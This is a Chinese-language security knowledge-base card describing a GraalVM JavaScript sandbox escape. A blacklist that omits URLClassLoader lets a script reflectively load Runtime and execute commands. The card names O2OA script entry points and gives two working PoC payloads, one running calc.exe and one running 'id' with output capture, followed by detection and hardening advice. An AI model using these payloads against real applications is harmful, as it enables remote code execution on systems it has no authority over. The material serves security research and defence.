---
id: binary-pwn-sandbox-escape-graalvm-urlclassloader-blacklist-bypass
title: GraalVM allowHostClassLookup 黑名单遗漏 URLClassLoader：Java.type 取系统类加载器 loadClass Runtime 反射执行命令
type: scenario
domain: binary
path: binary/pwn/sandbox-escape
technique: graalvm-hostclasslookup-blacklist-urlclassloader-bypass
tags:
- graalvm
- polyglot
- sandbox-escape
- javascript
- java
- classloader
- blacklist-bypass
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-10'
updated: '2026-12-11'
verification:
  verified_by: V1059
  verified_at: '2026-12-11T02:58:20+08:00'
  notes: 已对照原文与图34核对：GraalVM脚本Context allowHostClassLoading(true)+HostAccess.ALL+allowHostClassLookup黑名单（Runtime/File/Path/ProcessBuilder/System/URL/URI/Class等，未含URLClassLoader），payload Java.type('java.net.URLClassLoader').getSystemClassLoader().loadClass('java.lang.Runtime')再反射exec，与原文逐字一致；与HostAccess.ALL注入对象getClass卡前置条件与入口不同，保留并列
url: /docs/binary/pwn/sandbox-escape/binary-pwn-sandbox-escape-graalvm-urlclassloader-blacklist-bypass/
draft: false
kb_aliases:
- GraalVM 黑名单绕过
- allowHostClassLookup 绕过
- URLClassLoader 沙箱逃逸
- GraalVM JS 脚本命令执行
- O2OA GraalVM RCE
- Java.type URLClassLoader
---

## 一句话结论

当应用用 GraalVM Polyglot 执行用户可控 JS，并试图用 `allowHostClassLookup` 的类名黑名单做沙箱（黑名单常见地只列 `Runtime`、`ProcessBuilder`、`File`、`System`、`URL`、`Class` 等）时，只要黑名单遗漏 `java.net.URLClassLoader`，脚本就能 `Java.type('java.net.URLClassLoader').getSystemClassLoader().loadClass('java.lang.Runtime')` 加载被禁类，再反射 `getMethod('getRuntime').invoke(null).exec("cmd")` 执行命令——`ClassLoader.loadClass` 是实例方法，不受类名查找谓词约束。

## 原理

- GraalVM 的 host class 访问由 `allowHostClassLoading` 与 `allowHostClassLookup(Predicate<String>)` 控制：前者允许加载宿主类，后者按类名决定 `Java.type("全限定名")` 是否放行。黑名单方案把危险类（Runtime/ProcessBuilder/File/System/URL/Class 等）判为 false。
- 黑名单的缺陷是“按名字、按枚举”而非按能力：`java.net.URLClassLoader` 本身不在黑名单，`Java.type` 因此放行；它继承自 `ClassLoader`，其静态方法 `getSystemClassLoader()` 返回系统类加载器实例，实例方法 `loadClass("java.lang.Runtime")` 直接按二进制名加载任意类，不经过 `allowHostClassLookup` 的谓词检查（谓词只作用于语言层的 host class lookup）。
- 拿到 `Class` 对象后，`getMethod('getRuntime').invoke(null)` 取得 Runtime 单例，`exec(String)` 执行命令；整个过程在 JVM 反射层完成，绕过 `allowCreateProcess`、`allowIO` 等 Context 限制。
- 黑名单里即使包含 `Class` 也无济于事：脚本没有直接 `Java.type('java.lang.Class')`，而是通过 `loadClass` 的返回值获得 Class 对象，谓词不会对返回值再次做类名审核。
- 这类“黑名单漏一个反射/类加载入口即可逃逸”的问题在低代码/报表/配置脚本场景很常见：脚本执行点包括密码生成脚本、代理/定时任务脚本、数据查询原生 SQL 脚本等，只要管理员或越权用户能写入脚本，就等价于 RCE。

## 触发条件

- 宿主应用使用 GraalVM Polyglot（GraalJS）执行用户可控脚本（管理后台配置、规则引擎、低代码表达式、报表脚本等）。
- Context 启用 `allowHostClassLoading(true)` 并使用 `allowHostClassLookup` 黑名单过滤类名（而非 `HostAccess.NONE`、`HostAccess.EXPLICIT` 或 deny-all 谓词）。
- 黑名单遗漏可用的类加载/反射入口（如 `java.net.URLClassLoader`、其它 ClassLoader 子类、`MethodHandles` 等）。
- 脚本写入者具有相应后台权限或存在越权/未授权写入口。

## 利用步骤

1. 确认脚本执行点为 GraalVM JS，且可用 `Java.type` 访问宿主类；探测黑名单（尝试 `Java.type('java.lang.Runtime')` 应被拒）。
2. 尝试黑名单未覆盖的类加载入口：`Java.type('java.net.URLClassLoader')`。
3. `getSystemClassLoader().loadClass('java.lang.Runtime')` 得到 Runtime 类。
4. `getMethod('getRuntime').invoke(null)` 取单例，`exec("cmd")` 执行命令；必要时继续反射 `Process.getInputStream` 读取输出。
5. 在 O2OA 一类系统中，把 payload 写入“密码配置-初始密码脚本”并保存，再新增用户触发密码生成；或写入代理脚本/数据查询脚本，由对应业务动作触发。

## PoC

```javascript
var u = Java.type('java.net.URLClassLoader');
r = u.getSystemClassLoader().loadClass("java.lang.Runtime");
g = r.getMethod('getRuntime').invoke(null).exec("calc.exe");
```

带输出的等价写法：

```javascript
var cl = Java.type('java.net.URLClassLoader').getSystemClassLoader();
var rtClass = cl.loadClass('java.lang.Runtime');
var rt = rtClass.getMethod('getRuntime').invoke(null);
var proc = rtClass.getMethod('exec', cl.loadClass('java.lang.String')).invoke(rt, 'id');
var br = cl.loadClass('java.io.BufferedReader')
    .getConstructor(cl.loadClass('java.io.Reader'))
    .newInstance(cl.loadClass('java.io.InputStreamReader')
        .getConstructor(cl.loadClass('java.io.InputStream'))
        .newInstance(cl.loadClass('java.lang.Process').getMethod('getInputStream').invoke(proc)));
var line; while ((line = br.readLine()) != null) { print(line); }
```

## 变体与关联

- 变体：黑名单若补上 `URLClassLoader`，还可寻找其它可返回/加载类的入口（自定义 ClassLoader 子类、`MethodHandles.Lookup`、未列入黑名单的脚本引擎/序列化类等）；根本上应使用白名单。
- 变体：`HostAccess.ALL` 且向脚本注入宿主对象时，可走注入对象的 `getClass().getClassLoader().loadClass(...)` 路径（库内 GraalVM HostAccess.ALL 卡）。
- 关联：GraalVM 隐式 toString/异常栈信息泄露卡（逃逸前的情报收集）；Java 脚本引擎/表达式注入类卡。
- 边界：`allowHostClassLookup` 为 deny-all、`HostAccess.NONE/EXPLICIT`、禁用 host class loading、或把脚本执行放到独立低权限进程时，本链不成立。

## 检测与防御

- 检测：脚本内容出现 `Java.type`、`URLClassLoader`、`getSystemClassLoader`、`loadClass`、`getMethod`、`invoke`、`Runtime` 等特征；GraalVM 脚本异常栈中出现反射调用；业务侧出现异常的进程创建。
- 防御：不要执行不可信脚本；必须执行时使用白名单（`allowHostClassLookup` 只放行明确的类，且关闭 host class loading），并配合 `HostAccess.EXPLICIT`/`NONE`。
- 加固：脚本执行放入独立进程/容器并做系统调用与网络限制；对脚本管理接口做严格授权与审计；升级 GraalVM 与业务组件。
